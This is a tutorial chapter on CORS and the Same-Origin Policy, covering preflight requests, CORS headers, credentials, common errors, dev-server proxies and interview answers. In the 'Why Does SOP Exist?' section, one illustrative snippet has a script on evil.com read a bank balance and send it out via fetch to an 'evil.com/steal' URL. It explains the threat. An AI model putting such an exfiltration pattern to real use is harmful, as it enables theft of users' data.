# 21. CORS (Cross-Origin Resource Sharing)

## Concept Summary

**CORS** is a browser security mechanism that controls how web pages on one **origin** can request resources from a **different origin**. It is built on top of the **Same-Origin Policy (SOP)**, one of the foundational security pillars of the web.

By default, browsers **block** cross-origin requests made from JavaScript (e.g., `fetch`, `XMLHttpRequest`). CORS provides a way for the **server** to explicitly declare which origins, methods, and headers are allowed, using a set of HTTP response headers. The browser enforces these rules -- CORS is a browser-enforced mechanism, not a server-enforced one.

Understanding CORS is critical because virtually every modern web application communicates with APIs on different origins, and CORS errors are among the most common issues developers encounter.

---

## Core Concepts

### 1. Same-Origin Policy (SOP)

The **Same-Origin Policy** is a browser security feature that restricts how documents or scripts loaded from one origin can interact with resources from another origin.

**What is an "Origin"?**

An origin is defined by three components: **Protocol (scheme) + Domain (hostname) + Port**.

```
Origin = Protocol + Domain + Port

Example: https://example.com:443

  Protocol:  https
  Domain:    example.com
  Port:      443 (default for HTTPS)
```

**Same-Origin vs Cross-Origin Examples:**

```
Base URL: https://example.com

+------------------------------------------+--------+----------------------------+
| URL                                      | Same?  | Reason                     |
+------------------------------------------+--------+----------------------------+
| https://example.com/page1                |  YES   | Same protocol/domain/port  |
| https://example.com/page2                |  YES   | Path doesn't matter        |
| https://example.com:443/api              |  YES   | 443 is default for HTTPS   |
| http://example.com                       |  NO    | Different protocol         |
| https://api.example.com                  |  NO    | Different subdomain        |
| https://example.com:8080                 |  NO    | Different port             |
| https://other.com                        |  NO    | Different domain           |
| https://example.com:443/path?query=1     |  YES   | Query params don't matter  |
+------------------------------------------+--------+----------------------------+
```

**Why Does SOP Exist?**

Without SOP, any website you visit could make requests to other websites you are logged into (like your bank, email, social media) and read the responses. The SOP prevents this:

```
Without SOP (DANGEROUS):

  User visits evil.com while logged into bank.com

  evil.com script:
    fetch("https://bank.com/api/account-balance")
      .then(res => res.json())
      .then(data => {
        // Evil site reads user's bank balance!
        fetch("https://evil.com/steal?balance=" + data.balance);
      });

With SOP (SAFE):

  Browser BLOCKS the response from bank.com
  because evil.com and bank.com are different origins.
  The request may still be sent, but the browser refuses
  to let evil.com's JavaScript read the response.
```

**Important:** SOP restricts **reading** cross-origin responses, not **sending** requests. The browser may send the request, but blocks the JavaScript from accessing the response. (This distinction matters for CSRF understanding.)

**What SOP Does NOT Block:**
- `<img src="https://other.com/image.png">` -- images load cross-origin.
- `<link href="https://other.com/style.css">` -- stylesheets load cross-origin.
- `<script src="https://other.com/script.js">` -- scripts load cross-origin.
- `<form action="https://other.com/submit">` -- form submissions are allowed.
- `<iframe src="https://other.com/">` -- iframes load cross-origin (but JS cannot access iframe content).

SOP specifically restricts **programmatic cross-origin requests** (fetch, XMLHttpRequest, and cross-origin reads from JavaScript).

---

### 2. What is CORS?

**CORS (Cross-Origin Resource Sharing)** is a protocol that allows servers to relax the Same-Origin Policy selectively. It uses HTTP headers to tell the browser: "I give permission for origin X to read my responses."

```
CORS Flow Overview:

  Browser (on https://app.com)           Server (https://api.com)
    |                                       |
    |   "I want data from api.com"          |
    |                                       |
    |-- fetch("https://api.com/data") ----> |
    |   Origin: https://app.com             |
    |                                       |
    |                                       | Server checks: "Is app.com allowed?"
    |                                       |
    |<-- 200 OK --------------------------- |
    |   Access-Control-Allow-Origin:        |
    |     https://app.com                   |
    |                                       |
    | Browser checks: "Does                 |
    |   Access-Control-Allow-Origin         |
    |   match my origin?"                   |
    |                                       |
    | YES --> JavaScript can read response  |
    | NO  --> Browser blocks response,      |
    |         throws CORS error             |
```

**Key Points:**
- CORS is enforced by the **browser**, not the server. The server just sets headers; the browser decides whether to block or allow.
- The server's response actually reaches the browser -- the browser just prevents JavaScript from reading it if CORS headers are missing or incorrect.
- CORS does not apply to server-to-server requests. It is purely a browser security feature. A Node.js server making HTTP requests to another server does not encounter CORS.

---

### 3. Simple Requests vs Preflight Requests

CORS divides requests into two categories: **simple requests** and **preflighted requests**. The browser automatically determines which category a request falls into.

#### Simple Requests (No Preflight)

A request is "simple" if it meets ALL of these criteria:

1. **Method** is one of: `GET`, `HEAD`, `POST`
2. **Headers** are only "CORS-safelisted" headers:
   - `Accept`
   - `Accept-Language`
   - `Content-Language`
   - `Content-Type` (with restrictions below)
3. **Content-Type** (if present) is one of:
   - `text/plain`
   - `multipart/form-data`
   - `application/x-www-form-urlencoded`
4. No `ReadableStream` is used in the request.
5. No event listeners are registered on the `XMLHttpRequest.upload` object.

For simple requests, the browser sends the request directly with an `Origin` header:

```
Simple Request Flow:

  Browser                                Server
    |                                      |
    |--- GET /api/data ------------------> |
    |    Origin: https://app.com           |
    |                                      |
    |<-- 200 OK -------------------------- |
    |    Access-Control-Allow-Origin:      |
    |      https://app.com                 |
    |                                      |
    | Browser sees matching ACAO header    |
    | --> Response is available to JS      |
```

```js
// This is a "simple" request -- no preflight needed
fetch("https://api.com/data")
  .then((res) => res.json())
  .then((data) => console.log(data));

// GET method, no custom headers, no Content-Type needed
// --> Simple request, sent directly
```

#### Preflight Requests (OPTIONS First)

If a request does NOT meet the "simple" criteria, the browser sends a **preflight request** -- an HTTP `OPTIONS` request -- to check if the actual request is allowed.

Common triggers for preflight:
- Methods: `PUT`, `DELETE`, `PATCH`
- `POST` with `Content-Type: application/json`
- Custom headers (e.g., `Authorization`, `X-Custom-Header`)

```
Preflight Request Flow:

  Browser                                    Server
    |                                          |
    | Step 1: Preflight (automatic)            |
    |--- OPTIONS /api/data ------------------> |
    |    Origin: https://app.com               |
    |    Access-Control-Request-Method: PUT     |
    |    Access-Control-Request-Headers:        |
    |      Content-Type, Authorization         |
    |                                          |
    |<-- 204 No Content ---------------------- |
    |    Access-Control-Allow-Origin:          |
    |      https://app.com                     |
    |    Access-Control-Allow-Methods:         |
    |      GET, PUT, POST, DELETE              |
    |    Access-Control-Allow-Headers:         |
    |      Content-Type, Authorization         |
    |    Access-Control-Max-Age: 600           |
    |                                          |
    | Browser checks preflight response:       |
    | "Is PUT allowed? Are my headers allowed?"|
    |                                          |
    | YES --> Proceed to actual request        |
    |                                          |
    | Step 2: Actual request                   |
    |--- PUT /api/data ----------------------> |
    |    Origin: https://app.com               |
    |    Content-Type: application/json         |
    |    Authorization: Bearer token123        |
    |    Body: {"name": "Akshay"}              |
    |                                          |
    |<-- 200 OK ------------------------------ |
    |    Access-Control-Allow-Origin:          |
    |      https://app.com                     |
    |                                          |
    | Browser allows JS to read response       |
```

```js
// This triggers a PREFLIGHT because:
// 1. Content-Type is "application/json" (not in simple list)
// 2. "Authorization" is a custom header
fetch("https://api.com/data", {
  method: "PUT",
  headers: {
    "Content-Type": "application/json",
    Authorization: "Bearer token123",
  },
  body: JSON.stringify({ name: "Akshay" }),
});

// The browser automatically sends OPTIONS first.
// You do NOT write the OPTIONS request -- the browser does it for you.
```

---

### 4. CORS HTTP Headers (Complete Reference)

#### Response Headers (Server Sets These)

```
+-----------------------------------------+-----------------------------------------------+
| Header                                  | Description                                   |
+-----------------------------------------+-----------------------------------------------+
| Access-Control-Allow-Origin             | Which origins are allowed.                    |
|                                         | Value: "*" (any origin) or a specific origin  |
|                                         | like "https://app.com".                       |
|                                         | Only ONE origin can be specified (not a list). |
|                                         | Server must dynamically set based on request. |
+-----------------------------------------+-----------------------------------------------+
| Access-Control-Allow-Methods            | Which HTTP methods are allowed.               |
|                                         | Example: "GET, POST, PUT, DELETE"             |
|                                         | Sent in preflight response.                   |
+-----------------------------------------+-----------------------------------------------+
| Access-Control-Allow-Headers            | Which request headers are allowed.            |
|                                         | Example: "Content-Type, Authorization"        |
|                                         | Sent in preflight response.                   |
+-----------------------------------------+-----------------------------------------------+
| Access-Control-Allow-Credentials        | Whether requests can include credentials      |
|                                         | (cookies, Authorization header).              |
|                                         | Value: "true" or absent.                      |
|                                         | Cannot be used with Allow-Origin: *           |
+-----------------------------------------+-----------------------------------------------+
| Access-Control-Max-Age                  | How long (in seconds) the preflight result    |
|                                         | can be cached by the browser.                 |
|                                         | Example: "600" (10 minutes)                   |
|                                         | Avoids repeated OPTIONS requests.             |
+-----------------------------------------+-----------------------------------------------+
| Access-Control-Expose-Headers           | Which response headers JavaScript can access. |
|                                         | By default, JS can only read "simple" headers:|
|                                         | Cache-Control, Content-Language,              |
|                                         | Content-Type, Expires, Last-Modified, Pragma. |
|                                         | Use this to expose custom headers.            |
|                                         | Example: "X-Request-Id, X-Total-Count"        |
+-----------------------------------------+-----------------------------------------------+
```

#### Request Headers (Browser Sets These Automatically)

```
+-----------------------------------------+-----------------------------------------------+
| Header                                  | Description                                   |
+-----------------------------------------+-----------------------------------------------+
| Origin                                  | The origin of the requesting page.            |
|                                         | Sent automatically by the browser.            |
|                                         | Example: "https://app.com"                    |
+-----------------------------------------+-----------------------------------------------+
| Access-Control-Request-Method           | The HTTP method of the actual request.        |
|                                         | Sent only in preflight (OPTIONS) requests.    |
|                                         | Example: "PUT"                                |
+-----------------------------------------+-----------------------------------------------+
| Access-Control-Request-Headers          | The custom headers the actual request will    |
|                                         | include. Sent only in preflight requests.     |
|                                         | Example: "Content-Type, Authorization"        |
+-----------------------------------------+-----------------------------------------------+
```

---

### 5. Credentials and CORS

By default, cross-origin requests made with `fetch` do **not** include cookies, HTTP authentication, or TLS client certificates. To include credentials, both the client and server must opt in.

```
Without Credentials (Default):

  Browser (https://app.com)              Server (https://api.com)
    |--- GET /data ----------------------> |
    |    Origin: https://app.com           |
    |    (NO cookies sent)                 |
    |                                      |
    |<-- 200 OK -------------------------- |
    |    Access-Control-Allow-Origin: *    |  <-- Wildcard is fine here
```

```
With Credentials:

  Browser (https://app.com)              Server (https://api.com)
    |--- GET /data ----------------------> |
    |    Origin: https://app.com           |
    |    Cookie: session=abc123            |  <-- Cookie IS sent
    |                                      |
    |<-- 200 OK -------------------------- |
    |    Access-Control-Allow-Origin:      |
    |      https://app.com                 |  <-- MUST be specific origin, NOT *
    |    Access-Control-Allow-Credentials: |
    |      true                            |  <-- REQUIRED
```

**Client-Side:**

```js
// fetch API
fetch("https://api.com/data", {
  credentials: "include", // Send cookies with cross-origin request
});

// XMLHttpRequest
const xhr = new XMLHttpRequest();
xhr.withCredentials = true;
xhr.open("GET", "https://api.com/data");
xhr.send();
```

**Server-Side Requirements:**
1. `Access-Control-Allow-Credentials: true` must be present.
2. `Access-Control-Allow-Origin` **CANNOT** be `*` -- it must be the exact requesting origin.
3. `Access-Control-Allow-Headers` and `Access-Control-Allow-Methods` also **CANNOT** be `*` when credentials are included.

```
CRITICAL RULE:
  credentials: "include"  +  Access-Control-Allow-Origin: *  =  BLOCKED!

  The browser will refuse the response because wildcard origin
  with credentials is considered a security risk.
  The server MUST echo back the specific origin.
```

---

### 6. Common CORS Errors and Fixes

**Error 1: "No 'Access-Control-Allow-Origin' header is present on the requested resource"**

```
Cause:  The server response does not include the
        Access-Control-Allow-Origin header.

Fix:    Configure the server to add the header.

        // Express.js example:
        app.use((req, res, next) => {
          res.header("Access-Control-Allow-Origin", "https://app.com");
          next();
        });

        // Or use the cors middleware:
        const cors = require("cors");
        app.use(cors({ origin: "https://app.com" }));
```

**Error 2: "The value of the 'Access-Control-Allow-Origin' header must not be the wildcard '*' when the request's credentials mode is 'include'"**

```
Cause:  You're sending credentials (cookies) but the server
        responds with Access-Control-Allow-Origin: *

Fix:    Server must respond with the SPECIFIC origin:
        Access-Control-Allow-Origin: https://app.com

        // Express.js:
        app.use(cors({
          origin: "https://app.com",
          credentials: true,
        }));
```

**Error 3: "Method PUT is not allowed by Access-Control-Allow-Methods"**

```
Cause:  The preflight response does not include the
        requested method in Access-Control-Allow-Methods.

Fix:    Add the method to the server's allowed methods:
        Access-Control-Allow-Methods: GET, POST, PUT, DELETE, PATCH
```

**Error 4: "Request header field authorization is not allowed by Access-Control-Allow-Headers"**

```
Cause:  The preflight response does not include the
        custom header in Access-Control-Allow-Headers.

Fix:    Add the header to the server's allowed headers:
        Access-Control-Allow-Headers: Content-Type, Authorization
```

**Error 5: Preflight response is not successful (e.g., 405 Method Not Allowed)**

```
Cause:  The server does not handle OPTIONS requests,
        or a middleware/framework rejects them.

Fix:    Ensure the server responds to OPTIONS requests
        with appropriate CORS headers and a 2xx status code.

        // Express.js -- handle OPTIONS for all routes:
        app.options("*", cors());  // or manually:
        app.options("*", (req, res) => {
          res.header("Access-Control-Allow-Origin", "https://app.com");
          res.header("Access-Control-Allow-Methods", "GET,POST,PUT,DELETE");
          res.header("Access-Control-Allow-Headers", "Content-Type,Authorization");
          res.sendStatus(204);
        });
```

---

### 7. Workarounds and Solutions

#### A. Server-Side CORS Configuration (Proper Fix)

```js
// Express.js with cors package
const express = require("express");
const cors = require("cors");
const app = express();

// Allow specific origin
app.use(cors({
  origin: "https://app.com",
  methods: ["GET", "POST", "PUT", "DELETE"],
  allowedHeaders: ["Content-Type", "Authorization"],
  credentials: true,
  maxAge: 600, // Cache preflight for 10 minutes
}));

// Allow multiple origins
const allowedOrigins = ["https://app.com", "https://admin.com"];
app.use(cors({
  origin: (origin, callback) => {
    // Allow requests with no origin (like mobile apps, curl)
    if (!origin || allowedOrigins.includes(origin)) {
      callback(null, true);
    } else {
      callback(new Error("Not allowed by CORS"));
    }
  },
  credentials: true,
}));
```

#### B. Proxy (Same-Origin Request Through Your Server)

Instead of making a cross-origin request from the browser, make a same-origin request to your own server, which then forwards it to the external API.

```
Without Proxy (CORS error):

  Browser (https://app.com)                External API (https://api.com)
    |--- fetch("https://api.com/data") -->   |
    |    CORS ERROR!                         |

With Proxy (No CORS issue):

  Browser (https://app.com)    Your Server (https://app.com)    External API (https://api.com)
    |--- fetch("/api/data") --> |                                 |
    |    Same-origin!           |--- HTTP request to api.com ---> |
    |    No CORS needed!        |<-- Response ------------------- |
    |<-- Response ------------- |
```

```js
// Vite dev server proxy (vite.config.js)
export default {
  server: {
    proxy: {
      "/api": {
        target: "https://api.com",
        changeOrigin: true,
        rewrite: (path) => path.replace(/^\/api/, ""),
      },
    },
  },
};

// Now fetch("/api/data") in the browser
// proxies to https://api.com/data
// No CORS error in development!
```

```js
// Webpack dev server proxy (webpack.config.js)
module.exports = {
  devServer: {
    proxy: {
      "/api": {
        target: "https://api.com",
        changeOrigin: true,
        pathRewrite: { "^/api": "" },
      },
    },
  },
};
```

#### C. JSONP (Legacy -- Avoid in Modern Code)

JSONP exploits the fact that `<script>` tags can load cross-origin resources. The server wraps the response in a function call, and the browser executes it.

```js
// Client:
function handleData(data) {
  console.log(data);
}
// <script src="https://api.com/data?callback=handleData"></script>

// Server responds with:
// handleData({"name":"Akshay","age":30});

// Problems with JSONP:
// - Only supports GET requests
// - Security risk (executing arbitrary code from external source)
// - No error handling
// - Being replaced by CORS everywhere
```

---

### 8. CORS in Different Contexts

**Fetch API:**

```js
// Simple request (no preflight)
fetch("https://api.com/data");

// With credentials
fetch("https://api.com/data", { credentials: "include" });

// mode: "cors" is the default for cross-origin requests
fetch("https://api.com/data", { mode: "cors" });

// mode: "no-cors" -- makes the request but you CANNOT read the response
// Used for things like <img> and tracking pixels from JS
fetch("https://api.com/track", { mode: "no-cors", method: "POST" });
// Response is "opaque" -- .status is 0, .body is null

// mode: "same-origin" -- blocks cross-origin requests entirely
fetch("https://api.com/data", { mode: "same-origin" });
// TypeError: Failed to fetch (if cross-origin)
```

**Images and Canvas (Tainted Canvas):**

```js
// Images load cross-origin without CORS, but if you draw one
// onto a canvas and try to read pixels, the canvas is "tainted":
const img = new Image();
img.src = "https://other.com/image.png";
img.onload = () => {
  const canvas = document.createElement("canvas");
  const ctx = canvas.getContext("2d");
  ctx.drawImage(img, 0, 0);

  // This throws SecurityError -- canvas is tainted!
  const pixels = ctx.getImageData(0, 0, 100, 100);
};

// Fix: Use crossOrigin attribute (server must also set ACAO header)
const img2 = new Image();
img2.crossOrigin = "anonymous";  // or "use-credentials"
img2.src = "https://other.com/image.png";
// Now getImageData works IF the server sends CORS headers
```

**Fonts:**

```
@font-face requires CORS. If you load a font from a CDN,
the CDN must serve it with Access-Control-Allow-Origin header.
Otherwise, the font will not load.
```

---

## Code Examples

### Example 1: Basic Cross-Origin Fetch

```js
// Frontend: https://app.com
// This makes a simple GET request -- no preflight
async function fetchUsers() {
  try {
    const response = await fetch("https://api.com/users");

    // If the server does NOT set Access-Control-Allow-Origin,
    // the browser throws a CORS error here, and the catch block runs.

    const data = await response.json();
    console.log(data);
  } catch (error) {
    console.error("CORS error or network failure:", error);
    // The error message is intentionally vague for security.
    // You won't get details about why it was blocked.
  }
}
```

### Example 2: POST with JSON (Triggers Preflight)

```js
// Frontend: https://app.com
// Content-Type: application/json triggers a preflight (OPTIONS request)
async function createUser(userData) {
  const response = await fetch("https://api.com/users", {
    method: "POST",
    headers: {
      "Content-Type": "application/json",   // <-- Triggers preflight!
      Authorization: "Bearer mytoken123",    // <-- Also triggers preflight!
    },
    body: JSON.stringify(userData),
  });

  // Behind the scenes, the browser sends this FIRST:
  //
  //   OPTIONS /users HTTP/1.1
  //   Host: api.com
  //   Origin: https://app.com
  //   Access-Control-Request-Method: POST
  //   Access-Control-Request-Headers: content-type, authorization
  //
  // Server must respond with:
  //
  //   HTTP/1.1 204 No Content
  //   Access-Control-Allow-Origin: https://app.com
  //   Access-Control-Allow-Methods: POST
  //   Access-Control-Allow-Headers: Content-Type, Authorization
  //
  // Only THEN does the browser send the actual POST request.

  return response.json();
}
```

### Example 3: Express.js CORS Configuration

```js
const express = require("express");
const cors = require("cors");
const app = express();

// Option 1: Allow all origins (development only!)
app.use(cors());
// Sets: Access-Control-Allow-Origin: *

// Option 2: Allow specific origin
app.use(cors({ origin: "https://app.com" }));

// Option 3: Dynamic origin with credentials
app.use(cors({
  origin: (origin, callback) => {
    const whitelist = [
      "https://app.com",
      "https://staging.app.com",
      "http://localhost:3000",
    ];
    if (!origin || whitelist.includes(origin)) {
      callback(null, true);
    } else {
      callback(new Error(`Origin ${origin} not allowed by CORS`));
    }
  },
  credentials: true,
  methods: ["GET", "POST", "PUT", "DELETE", "PATCH"],
  allowedHeaders: ["Content-Type", "Authorization", "X-Requested-With"],
  exposedHeaders: ["X-Total-Count", "X-Request-Id"],
  maxAge: 600, // Cache preflight for 10 minutes
}));

// Option 4: Manual CORS (without cors package)
app.use((req, res, next) => {
  res.header("Access-Control-Allow-Origin", "https://app.com");
  res.header("Access-Control-Allow-Methods", "GET,POST,PUT,DELETE");
  res.header("Access-Control-Allow-Headers", "Content-Type,Authorization");
  res.header("Access-Control-Allow-Credentials", "true");
  res.header("Access-Control-Max-Age", "600");

  // Handle preflight
  if (req.method === "OPTIONS") {
    return res.sendStatus(204);
  }
  next();
});
```

### Example 4: Credentials with CORS (Cookies Cross-Origin)

```js
// Frontend: https://app.com

// Login: server sets a cookie
await fetch("https://api.com/login", {
  method: "POST",
  headers: { "Content-Type": "application/json" },
  credentials: "include",   // <-- Send and receive cookies cross-origin
  body: JSON.stringify({ email: "user@test.com", password: "secret" }),
});
// Server responds with:
//   Set-Cookie: session=abc123; HttpOnly; Secure; SameSite=None
//   Access-Control-Allow-Origin: https://app.com  (NOT *)
//   Access-Control-Allow-Credentials: true

// Subsequent request: cookie is sent automatically
const response = await fetch("https://api.com/profile", {
  credentials: "include",   // <-- Must include on EVERY request that needs cookies
});
// Browser sends:
//   Cookie: session=abc123
//   Origin: https://app.com

// GOTCHA: If the server responds with Access-Control-Allow-Origin: *
// instead of https://app.com, the browser BLOCKS the response!
```

### Example 5: Reading Custom Response Headers

```js
// By default, JavaScript can only read these "CORS-safelisted" response headers:
//   - Cache-Control
//   - Content-Language
//   - Content-Type
//   - Expires
//   - Last-Modified
//   - Pragma
//
// To read custom headers, the server must expose them.

// Server:
// Access-Control-Expose-Headers: X-Total-Count, X-Request-Id

// Frontend:
const response = await fetch("https://api.com/users");

// Without Expose-Headers, these return null:
console.log(response.headers.get("X-Total-Count")); // null (blocked!)

// With Expose-Headers set on server:
console.log(response.headers.get("X-Total-Count")); // "150" (accessible!)

// response.headers.get("Content-Type") always works (safelisted)
console.log(response.headers.get("Content-Type")); // "application/json"
```

### Example 6: Checking Origin in Your Own Server

```js
// A common pattern: dynamically set Access-Control-Allow-Origin
// based on the incoming Origin header.

const allowedOrigins = new Set([
  "https://app.com",
  "https://admin.app.com",
  "http://localhost:3000",
]);

app.use((req, res, next) => {
  const origin = req.headers.origin;

  if (allowedOrigins.has(origin)) {
    res.setHeader("Access-Control-Allow-Origin", origin);
    // IMPORTANT: When the origin varies, you must set Vary: Origin
    // so that caches don't serve a response with the wrong origin.
    res.setHeader("Vary", "Origin");
  }

  res.setHeader("Access-Control-Allow-Credentials", "true");
  res.setHeader("Access-Control-Allow-Methods", "GET,POST,PUT,DELETE");
  res.setHeader("Access-Control-Allow-Headers", "Content-Type,Authorization");

  if (req.method === "OPTIONS") {
    res.setHeader("Access-Control-Max-Age", "600");
    return res.sendStatus(204);
  }

  next();
});

// WHY Vary: Origin?
// If a CDN caches the response with Access-Control-Allow-Origin: https://app.com
// and then https://admin.app.com makes the same request, the CDN might serve
// the cached response with the wrong origin header. Vary: Origin tells caches
// that the response varies based on the Origin header.
```

### Example 7: no-cors Mode (Opaque Response)

```js
// mode: "no-cors" tells the browser: "I know this is cross-origin,
// I don't need to read the response, just send the request."

// Use case: sending analytics or tracking data
fetch("https://analytics.com/track", {
  method: "POST",
  mode: "no-cors",
  body: JSON.stringify({ event: "page_view", url: location.href }),
});

// The request IS sent, but:
// - response.status is 0
// - response.type is "opaque"
// - response.body is null
// - You CANNOT read any response data
// - No CORS error is thrown

// This is useful when you just want to "fire and forget"
// and don't care about the response.
```

---

## Edge Cases & Gotchas

1. **`Access-Control-Allow-Origin` cannot list multiple origins.**
   You cannot do `Access-Control-Allow-Origin: https://app.com, https://admin.com`. It must be a single origin or `*`. To support multiple origins, the server must dynamically read the `Origin` request header, check against a whitelist, and echo back the matching origin. Always include `Vary: Origin` in this case.

2. **CORS does not block the request, it blocks the response.**
   Even when CORS fails, the browser may still send the request (and the server processes it). The browser only prevents JavaScript from reading the response. This means **CORS is not a substitute for server-side authentication/authorization**. Your API must still validate tokens, sessions, etc.

3. **CORS errors are intentionally vague in JavaScript.**
   For security reasons, `fetch` catch blocks do not reveal whether the failure was due to CORS, a network error, or DNS failure. The error is always generic (`TypeError: Failed to fetch`). Check the browser's DevTools Network tab and Console for detailed CORS error messages.

4. **Preflight caching (`Access-Control-Max-Age`) varies by browser.**
   Chrome caps `Max-Age` at 2 hours (7200 seconds). Firefox caps at 24 hours. Below these caps, the browser caches the preflight result and skips sending OPTIONS for subsequent requests to the same URL.

5. **Redirects and CORS.**
   If a cross-origin request results in a redirect to another origin, the browser may block it depending on the request type. Simple requests follow redirects, but preflighted requests that redirect will fail. The server should respond at the final URL with proper CORS headers.

6. **`null` origin.**
   Some requests have an `Origin` of `null` (e.g., requests from `file://` protocol, sandboxed iframes, redirected cross-origin requests). Never whitelist `null` as an allowed origin, because any page can create a sandboxed iframe that sends `Origin: null`.

7. **`Vary: Origin` header is critical for caching.**
   If your server dynamically sets `Access-Control-Allow-Origin` based on the request's `Origin`, you must include `Vary: Origin`. Otherwise, CDNs or browser caches might serve a cached response with the wrong allowed origin, causing CORS errors for other origins.

8. **Private Network Access (formerly CORS-RFC1918).**
   Modern browsers are adding restrictions for requests from public websites to private/local network addresses (e.g., `https://evil.com` trying to access `http://192.168.1.1`). This requires additional preflight headers (`Access-Control-Allow-Private-Network: true`).

---

## Interview Questions with Model Answers

### Q1: What is CORS and why does it exist?

**Model Answer:**

CORS (Cross-Origin Resource Sharing) is a browser mechanism that allows a server to indicate which origins (domains) are permitted to load its resources via cross-origin HTTP requests.

It exists because of the **Same-Origin Policy (SOP)**, a fundamental browser security feature that restricts JavaScript from making requests to origins different from the one that served the page. Without SOP, any website you visit could make requests to other sites you are logged into and read the responses, leading to data theft.

However, SOP is too restrictive for modern web applications that legitimately need to call APIs on different domains. CORS provides a controlled relaxation of SOP: the server sends specific HTTP headers (like `Access-Control-Allow-Origin`) that tell the browser which cross-origin requests are permitted.

It is important to understand that CORS is enforced by the **browser**, not the server. The server merely sets the headers; the browser decides whether to allow or block the JavaScript from reading the response. Server-to-server communication (e.g., between two backend services) is not affected by CORS at all.

---

### Q2: What is a preflight request and when does the browser send one?

**Model Answer:**

A preflight request is an automatic `OPTIONS` HTTP request that the browser sends before the actual cross-origin request to verify that the server permits it.

The browser sends a preflight when the request is not a "simple request." Specifically, a preflight is triggered when ANY of these conditions are true:

1. The HTTP method is anything other than `GET`, `HEAD`, or `POST` (e.g., `PUT`, `DELETE`, `PATCH`).
2. The request includes custom headers (e.g., `Authorization`, `X-Custom-Header`).
3. The `Content-Type` is something other than `text/plain`, `multipart/form-data`, or `application/x-www-form-urlencoded` (most commonly, `application/json` triggers it).

The preflight OPTIONS request includes `Access-Control-Request-Method` (the method of the actual request) and `Access-Control-Request-Headers` (any custom headers). The server must respond with `Access-Control-Allow-Methods` and `Access-Control-Allow-Headers` that permit the requested method and headers.

If the server's preflight response is satisfactory, the browser proceeds to send the actual request. If not, the browser blocks the request and throws a CORS error. The server can set `Access-Control-Max-Age` to cache the preflight result, avoiding repeated OPTIONS requests.

---

### Q3: How do you fix CORS errors?

**Model Answer:**

CORS errors originate from the server not sending the correct CORS headers. There are several approaches depending on the situation:

**1. Configure the server (preferred):** Add the appropriate CORS headers to the server's responses. In Express.js, the `cors` middleware makes this easy: `app.use(cors({ origin: "https://app.com" }))`. Ensure the server handles `OPTIONS` requests for preflights.

**2. Use a reverse proxy:** If you do not control the third-party API, set up a proxy on your own server. Your frontend makes same-origin requests to your server, which forwards them to the external API. Since server-to-server requests are not subject to CORS, this eliminates the issue. In development, tools like Vite and webpack-dev-server have built-in proxy configurations.

**3. For development only:** Use browser extensions that inject CORS headers, or start the browser with CORS checks disabled. These are strictly for development and must never be used in production.

**What NOT to do:**
- Do not set `Access-Control-Allow-Origin: *` with credentials -- the browser will block it.
- Do not rely on CORS for security -- always implement proper authentication and authorization on the server.
- Do not use JSONP -- it is a legacy hack with security risks.

---

### Q4: Why can't `Access-Control-Allow-Origin` be `*` when credentials are included?

**Model Answer:**

When a request includes credentials (cookies, HTTP authentication), the browser requires the server to specify the **exact origin** in `Access-Control-Allow-Origin` rather than using the wildcard `*`.

This is a security measure. If `*` were allowed with credentials, it would mean: "Any website on the internet can make authenticated requests to our API and read the responses." This would effectively negate the Same-Origin Policy's protection. A malicious site could make requests that include the user's cookies and read sensitive data from the response.

By requiring a specific origin (e.g., `https://app.com`), the server explicitly states: "Only this particular origin is allowed to make credentialed requests." This limits the attack surface to the explicitly whitelisted origin.

In practice, this means the server must dynamically read the `Origin` request header, verify it against a whitelist, and echo it back in the `Access-Control-Allow-Origin` response header. The same restriction applies to `Access-Control-Allow-Headers` and `Access-Control-Allow-Methods` -- they also cannot be `*` when credentials are included.

---

### Q5: What is the difference between Same-Origin Policy and CORS?

**Model Answer:**

The **Same-Origin Policy (SOP)** and **CORS** are two sides of the same coin:

**SOP is the restriction:** It is the browser's default security policy that blocks JavaScript from reading responses to cross-origin requests. SOP says "you can only access resources from your own origin."

**CORS is the relaxation:** It is the mechanism by which servers can selectively allow cross-origin access. CORS says "I (the server) permit specific origins to read my responses."

Think of SOP as a locked door and CORS as the key. SOP locks down all cross-origin communication by default. CORS provides a structured way for the server to hand out keys (via HTTP headers like `Access-Control-Allow-Origin`) to trusted origins.

Without SOP, there would be no need for CORS because everything would be allowed (and insecure). Without CORS, SOP would make it impossible for modern web apps to use APIs on different domains, breaking the architecture of virtually every modern web application.

SOP applies broadly to JavaScript-initiated requests but does NOT restrict certain HTML elements like `<img>`, `<script>`, `<link>`, and `<form>` -- these can load cross-origin resources freely (this is by design and predates SOP). CORS specifically governs programmatic requests made via `fetch` and `XMLHttpRequest`.

---

## Key Takeaways

- **Same-Origin Policy (SOP)** blocks cross-origin reads by default. An origin is defined by protocol + domain + port. Any difference in these three parts makes two URLs cross-origin.
- **CORS is a server-driven opt-in mechanism** that relaxes SOP. The server uses HTTP response headers to declare which origins, methods, and headers are allowed.
- **CORS is enforced by the browser, not the server.** The server sends headers; the browser decides whether to allow JavaScript to read the response. Server-to-server requests are unaffected by CORS.
- **Simple requests** (GET/HEAD/POST with basic headers) are sent directly with an `Origin` header. **Preflighted requests** (PUT/DELETE/PATCH, custom headers, `application/json`) trigger an automatic `OPTIONS` request first.
- **`Access-Control-Allow-Origin`** must be a single origin or `*` -- it cannot be a comma-separated list. To support multiple origins, dynamically echo the request's `Origin` after whitelist validation and include `Vary: Origin`.
- **Credentials (cookies) require special handling.** Both client (`credentials: "include"`) and server (`Access-Control-Allow-Credentials: true`) must opt in, and `Access-Control-Allow-Origin` cannot be `*`.
- **CORS does not block requests -- it blocks responses.** The server still receives and processes the request. CORS is not a security mechanism for the server; always implement proper authentication and authorization.
- **Common fix for CORS in development:** use a proxy in your dev server (Vite, webpack) so that requests appear same-origin. In production, configure the server with proper CORS headers.
- **Preflight results can be cached** with `Access-Control-Max-Age` to reduce repeated OPTIONS requests. Browsers cap the max cache duration (Chrome: 2 hours, Firefox: 24 hours).
- **Never whitelist `Origin: null`** because sandboxed iframes can forge this origin. Never rely on CORS alone for access control -- it is a browser feature, not a server security layer.
